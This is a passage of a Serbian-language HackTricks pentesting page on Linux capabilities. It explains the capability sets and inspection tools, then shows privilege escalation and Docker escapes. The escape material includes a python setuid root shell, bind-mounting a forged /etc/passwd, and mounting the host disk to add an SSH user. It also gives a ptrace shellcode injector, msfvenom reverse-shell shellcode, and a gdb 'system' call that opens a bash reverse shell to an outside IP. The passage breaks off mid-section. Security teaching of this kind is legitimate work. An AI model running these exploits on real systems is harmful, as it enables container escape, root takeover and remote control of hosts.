# <span class="translation-source-anchor" id="linux-capabilities"></span>Linux mogućnosti

{{#include ../../banners/hacktricks-training.md}}

Linux mogućnosti dele **root privilegije na manje, zasebne jedinice**, što procesima omogućava da imaju podskup privilegija. Time se smanjuje rizik tako što se nepotrebno ne dodeljuju pune root privilegije.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>Problem:

- Obični korisnici imaju ograničene dozvole za operacije kao što su otvaranje sirovih soketa ili vezivanje Internet portova ispod 1024; mogućnosti mogu da odobre samo potrebnu operaciju, umesto pune root privilegije.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>Skupovi mogućnosti:

Linux izlaže ove skupove mogućnosti po niti, a jezgro primenjuje njihova ograničenja kada proces menja akreditive ili izvršava datoteku.<sup>[[14]](#references)</sup>

1. **Nasleđene (CapInh)**:

   - **Svrha**: Određuje mogućnosti koje mogu doprineti dozvoljenom skupu nakon `execve()` kada izvršena datoteka ima odgovarajuće nasleđene mogućnosti datoteke.
   - **Funkcionalnost**: Skup nasleđenih mogućnosti niti zadržava se tokom `execve()`; sam po sebi ne čini te mogućnosti efektivnim.
   - **Ograničenja**: Dodavanje mogućnosti u ovaj skup ograničeno je dozvoljenim skupovima i skupovima granica.<sup>[[14]](#references)</sup>

2. **Efektivne (CapEff)**:

   - **Svrha**: Predstavlja mogućnosti koje proces stvarno koristi u datom trenutku.
   - **Funkcionalnost**: To je skup mogućnosti koje jezgro proverava da bi odobrilo dozvolu za različite operacije. Kod datoteka, ovaj skup može biti oznaka koja pokazuje da li se dozvoljene mogućnosti datoteke smatraju efektivnim.
   - **Značaj**: Efektivni skup je ključan za neposredne provere privilegija, jer predstavlja aktivni skup mogućnosti koje proces može da koristi.

3. **Dozvoljene (CapPrm)**:

   - **Svrha**: Definiše najveći skup mogućnosti koje proces može da poseduje.
   - **Funkcionalnost**: Proces može da unapredi mogućnost iz dozvoljenog skupa u svoj efektivni skup, čime stiče mogućnost da je koristi. Može i da ukloni mogućnosti iz svog dozvoljenog skupa.
   - **Granica**: Ako se mogućnost ukloni iz ovog skupa, obično se ne može vratiti bez izvršavanja datoteke koja je dodeljuje ili drugog privilegovanog prelaza.<sup>[[14]](#references)</sup>

4. **Granične (CapBnd)**:

   - **Svrha**: Ograničava mogućnosti koje proces može da dobije iz datoteke tokom `execve()` i mogućnosti koje može da doda u svoj nasleđeni skup.
   - **Funkcionalnost**: Skup se nasleđuje tokom `fork()` i zadržava tokom `execve()`; mogućnosti se mogu ukloniti iz njega ako pozivalac ima `CAP_SETPCAP`.
   - **Slučaj upotrebe**: Uklanjanje nepotrebnih mogućnosti iz ovog skupa ograničava kasnije sticanje privilegija.<sup>[[14]](#references)</sup>

5. **Ambijentalne (CapAmb)**:
   - **Svrha**: Omogućavaju da odabrane mogućnosti ostanu dozvoljene i efektivne tokom `execve()` neprivilegovanog programa.
   - **Функционалност**: Амбијенталне могућности се додају у нове дозвољене и ефективне скупове када извршена датотека није привилегована.
   - **Ограничења**: Могућност може бити амбијентална само док је присутна и у дозвољеном и у наследном скупу; извршавање датотеке са set-user-ID/set-group-ID битом или датотеке са могућностима брише амбијентални скуп.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>Могућности процеса и бинарних датотека

### <span class="translation-source-anchor" id="processes-capabilities"></span>Могућности процеса

Да бисте видели могућности одређеног процеса, користите датотеку **status** у директоријуму /proc. Пошто садржи више детаља, ограничимо приказ само на информације које се односе на могућности Linux-а.\
Имајте у виду да се за све покренуте процесе информације о могућностима чувају по нити, док се могућности датотека чувају у проширеним атрибутима `security.capability`.<sup>[[14]](#references)[[15]](#references)</sup>

Могућности су дефинисане у датотеци /usr/include/linux/capability.h

Могућности тренутног процеса можете пронаћи помоћу `cat /proc/self/status` или `capsh --print`, а могућности других процеса помоћу `/proc/<pid>/status`.<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

Ова команда би на већини система требало да прикаже пет редова са могућностима.<sup>[[15]](#references)</sup>

- CapInh = Наслеђене могућности
- CapPrm = Дозвољене могућности
- CapEff = Ефективне могућности
- CapBnd = Гранични скуп
- CapAmb = Скуп амбијенталних могућности

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

Ови хексадецимални бројеви нису разумљиви. Помоћу услужног програма `capsh` можемо да их декодирамо у називе могућности.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

Хајде сада да проверимо **могућности** које користи `ping`:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Иако то функционише, постоји и други, једноставнији начин. Да бисте видели могућности покренутог процеса, користите алатку **getpcaps** и наведите његов ID процеса (PID); прихвата и листу ID-јева процеса.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

Хајде да проверимо могућности програма `tcpdump` након што бинарној датотеци доделимо `cap_net_admin` и `cap_net_raw` за надгледање мреже (`tcpdump` ради у процесу 9562).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Као што видите, могућности се поклапају са резултатима два начина провере процеса. Алатка `getpcaps` користи libcap да би испитала могућности циљног процеса и исписује их у текстуалном облику; прихвата један или више PID-јева.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>Могућности бинарних датотека

Бинарне датотеке могу имати могућности датотека које се примењују приликом извршавања. На пример, бинарна датотека `ping` може имати могућност `cap_net_raw`.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

Можете **претражити бинарне датотеке са могућностима** помоћу `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>Уклањање могућности помоћу capsh

Ako uklonimo `CAP_NET_RAW` iz tekućeg skupa ograničenja, program kojem je ta mogućnost potrebna više ne bi trebalo da može da je koristi.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

Pored samog izlaza komande _capsh_ , i sama komanda _tcpdump_ trebalo bi da prijavi grešku.

> /bin/bash: /usr/sbin/tcpdump: Operacija nije dozvoljena

Greška pokazuje da `tcpdump` ne može da se izvrši sa traženom mogućnošću datoteke nakon što je `CAP_NET_RAW` uklonjen iz skupa ograničenja.

### <span class="translation-source-anchor" id="remove-capabilities"></span>Uklanjanje mogućnosti

Mogućnosti datoteke možete da uklonite pomoću komande `setcap -r`.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>Mogućnosti korisnika

Linux ne dodeljuje mogućnosti datoteke direktno korisniku koji se prijavljuje, ali PAM modul `pam_cap` može da postavi nasleđive mogućnosti za autentifikovane sesije koristeći datoteku `/etc/security/capability.conf`.<sup>[[16]](#references)</sup> Svaki unos preslikava imena ili brojeve mogućnosti, razdvojene zarezima, na jedno ili više korisničkih imena.<sup>[[17]](#references)</sup>
Primer datoteke:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>Mogućnosti okruženja

Kompiliranjem sledećeg programa moguće je **pokrenuti bash ljusku u okruženju koje obezbeđuje mogućnosti**.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

Unutar **bash ljuske koju je pokrenuo kompajlirani ambijentalni program** mogu se uočiti **nove mogućnosti** (običan korisnik neće imati nijednu mogućnost u odeljku „trenutno“).<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> Možete da **dodate samo mogućnosti koje su prisutne** i u dozvoljenom i u nasledivom skupu.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>Programi koji uzimaju u obzir mogućnosti/programi koji ih ne obrađuju

Program koji ne obrađuje mogućnosti jeste program sa mogućnostima datoteke koji ne koristi libcap za njihovo upravljanje. Ako je postavljen efektivni bit datoteke, kernel uključuje dozvoljene mogućnosti datoteke u efektivni skup procesa; izvršavanje može da ne uspe ako proces nije dobio sve dozvoljene mogućnosti.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>Mogućnosti servisa

Sistemski servis koji se izvršava kao root može da zadrži širok skup mogućnosti, osim ako ih njegovo okruženje izvršavanja ne ograničava. U jedinici systemd, `User=` određuje korisnika servisa, a `AmbientCapabilities=` dodaje imenovane mogućnosti u ambijentalni skup procesa koji se izvršava.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Mogućnosti u Docker kontejnerima

Docker pokreće kontejnere sa podrazumevanim skupom mogućnosti, koji se može promeniti pomoću opcija `--cap-add` i `--cap-drop`; primer kontejnera može se pregledati pomoću `amicontained`.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>Povećanje privilegija/izlazak iz kontejnera

Mogućnosti su korisne kada **želite da ograničite sopstvene procese nakon obavljanja privilegovanih operacija** (npr. nakon podešavanja chroot okruženja i povezivanja sa soketom). Međutim, mogu se zloupotrebiti tako što im se proslede zlonamerne komande ili argumenti koji se zatim izvršavaju kao root.<sup>[[2]](#references)</sup>

Programima možete nametnuti mogućnosti datoteke pomoću komande `setcap`, a proveriti ih pomoću komande `getcap`.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

За текстуалне вредности могућности датотеке, `+ep` додаје именовану могућност у ефективни и дозвољени скуп; `-` уклања изабране заставице.<sup>[[21]](#references)</sup>

Да бисте пронашли програме са могућностима у систему или фасцикли, користите `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>Пример експлоатације

У следећем примеру утврђено је да је бинарни фајл `/usr/bin/python2.6` рањив на ескалацију привилегија:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

**Могућности** које су потребне програму `tcpdump` да би **сваком кориснику омогућио пресретање пакета**:

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>Посебан случај изостављеног назива могућности

У текстуалном формату libcap-а, резултат команде `getcap myelf` који приказује `myelf =ep` значи да су **све могућности** означене као ефективне и дозвољене, уз ограничења скупа ограничења процеса који се извршава, корисничког простора имена и других ограничења извршавања. Празан скуп могућности датотеке записује се као `myelf =` (без `e` или `p`); разликује се од датотеке без атрибута могућности. Датотека са `=ep` сама по себи не мења UID процеса у root, али програм који може да користи `CAP_DAC_READ_SEARCH` или `CAP_DAC_OVERRIDE` може да чита датотеке које иначе не би могао да чита са својим Unix UID-ом. Проверите режим приступа стварне извршне датотеке, простор имена и ефективне могућности пре него што њене улазне опције третирате као привилеговани пут за читање датотека. Погледајте [текстуални формат могућности](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) у libcap-у и [понашање празних вредности](https://man7.org/linux/man-pages/man8/getcap.8.html).<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** је изузетно моћна могућност Linux-а, често изједначавана са готово root нивоом због обимних **административних привилегија**, као што су монтирање уређаја или манипулисање функцијама језгра. Иако је неопходна за контејнере који симулирају читаве системе, **`CAP_SYS_ADMIN` представља значајан безбедносни изазов**, нарочито у контејнеризованим окружењима, због могућности ескалације привилегија и компромитовања система. Зато њена употреба захтева строге безбедносне процене и опрезно управљање, уз изразиту предност уклањању ове могућности из контејнера намењених појединачним апликацијама, како би се поштовао **принцип најмањих привилегија** и смањила површина напада.<sup>[[14]](#references)</sup>

Код преласка између простора имена важно је одредити опсег: `setns()` проверава `CAP_SYS_ADMIN` у односу на кориснички простор имена који поседује циљни простор. За улазак у простор имена за монтирање потребан је и `CAP_SYS_CHROOT` у корисничком простору имена позиваоца. Стога могућност доступна само унутар приватног, поново мапираног корисничког простора имена не омогућава произвољан улазак у почетне просторе имена хоста.<sup>[[14]](#references)</sup>

**Пример са бинарном датотеком**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Помоћу Python-а можете да монтирате измењену датотеку _passwd_ преко стварне датотеке _passwd_ :

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

Затим **монтирајте** измењену датотеку `passwd` на `/etc/passwd`:

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

На крају ћете моћи да се **`su` пријавите као root** користећи лозинку „password“.

**Пример са окружењем (излазак из Docker контејнера)**

Омогућене могућности унутар Docker контејнера можете да проверите помоћу:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

У претходном излазу можете видети да је могућност SYS_ADMIN омогућена.<sup>[[14]](#references)</sup>

- **Монтирање**

Уз одговарајући приступ уређајима и просторима имена, ово може омогућити Docker контејнеру да **монтира диск хоста и приступа његовом садржају**. Чвор уређаја мора представљати стварни уређај хоста, cgroup уређаја мора то да дозволи, а за монтирање система датотека заснованог на блоковима потребан је `CAP_SYS_ADMIN` у почетном корисничком простору имена.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **Потпун приступ**

Претходном методом смо успели да приступимо диску хоста.\
Ако хост покреће **ssh** сервер, можете **направити корисника на монтираном диску** и приступати му преко SSH-а.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

Директно читање и писање у `/mnt/host` већ представља приступ систему датотека хоста. Завршни `chroot` само олакшава коришћење путања и додатно захтева `CAP_SYS_CHROOT`; то није корак којим се остварује бекство из контејнера.

## CAP_SYS_PTRACE

Уз `CAP_SYS_PTRACE`, процес може да прати и прегледа друге процесе видљиве у свом PID простору имена. Да бисте из Docker контејнера циљали процесе хоста, делите PID простор имена хоста помоћу `--pid=host` (или се придружите простору имена који садржи циљни процес).<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** омогућава коришћење функција за отклањање грешака и праћење системских позива које пружа `ptrace(2)`, као и позива за приступ меморији других процеса, попут `process_vm_readv(2)` и `process_vm_writev(2)`. Иако је моћна за дијагностику и надгледање, ако је `CAP_SYS_PTRACE` омогућен без рестриктивних мера, као што је seccomp филтер за `ptrace(2)`, може значајно да угрози безбедност система. Конкретно, може се злоупотребити за заобилажење других безбедносних ограничења, нарочито оних које намеће seccomp, као што показују [докази концепта (PoC), попут овог](https://gist.github.com/thejh/8346f47e359adecd1d53).<sup>[[10]](#references)</sup>

**Пример са бинарном датотеком (python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**Пример са бинарном датотеком (gdb)**

`gdb` са могућношћу `ptrace`:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

Могућност додељена програму за отклањање грешака само је повод за даљу проверу. Проверите да ли тренутни процес може да изврши ту тачну датотеку (укључујући дозволе групе и ACL-а), као и да ли је `CAP_SYS_PTRACE` делотворан након извршавања, као и да ли је циљни процес са вишим привилегијама видљив и да ли му се може приступити у истом PID простору имена. `no_new_privs`, монтирање са опцијом `nosuid`, скуп ограничења могућности, Yama, seccomp или LSM могу променити исход. Погледајте [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) и [документацију језгра о систему Yama](https://docs.kernel.org/admin-guide/LSM/Yama.html). Пописати метаподатке датотека и процеса без приступања циљном процесу.

Направите shellcode помоћу msfvenom-а за убацивање у меморију преко gdb-а

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

Отклањајте грешке у root процесу помоћу gdb-а и копирајте и налепите претходно генерисане gdb линије:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**Пример са окружењем (излазак из Docker контејнера) – још једна злоупотреба gdb-а**

Ако је **GDB** инсталиран (или можете да га инсталирате, на пример, помоћу `apk add gdb` или `apt install gdb`), можете **отклањати грешке у видљивом процесу хоста** и натерати га да позове функцију `system`. За ово је потребан делотворан `CAP_SYS_PTRACE` у корисничком простору имена циљног процеса и видљивост PID-ова хоста; **није** потребан `CAP_SYS_ADMIN`. Yama, стање које спречава исписивање меморије, seccomp и LSM смернице и даље могу да блокирају приступ процесу.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

Nećete moći da vidite izlaz izvršene komande, ali će je taj proces izvršiti (pa ćete dobiti obrnutu ljusku).

> [!WARNING]
> Ako dobijete grešku „U trenutnom kontekstu nema simbola „system““, pogledajte prethodni primer učitavanja shellcode-a u program pomoću gdb-a.

**Primer sa okruženjem (izlazak iz Docker kontejnera) — ubacivanje shellcode-a**

Omogućene mogućnosti unutar Docker kontejnera možete proveriti pomoću:

```bash
capsh --print
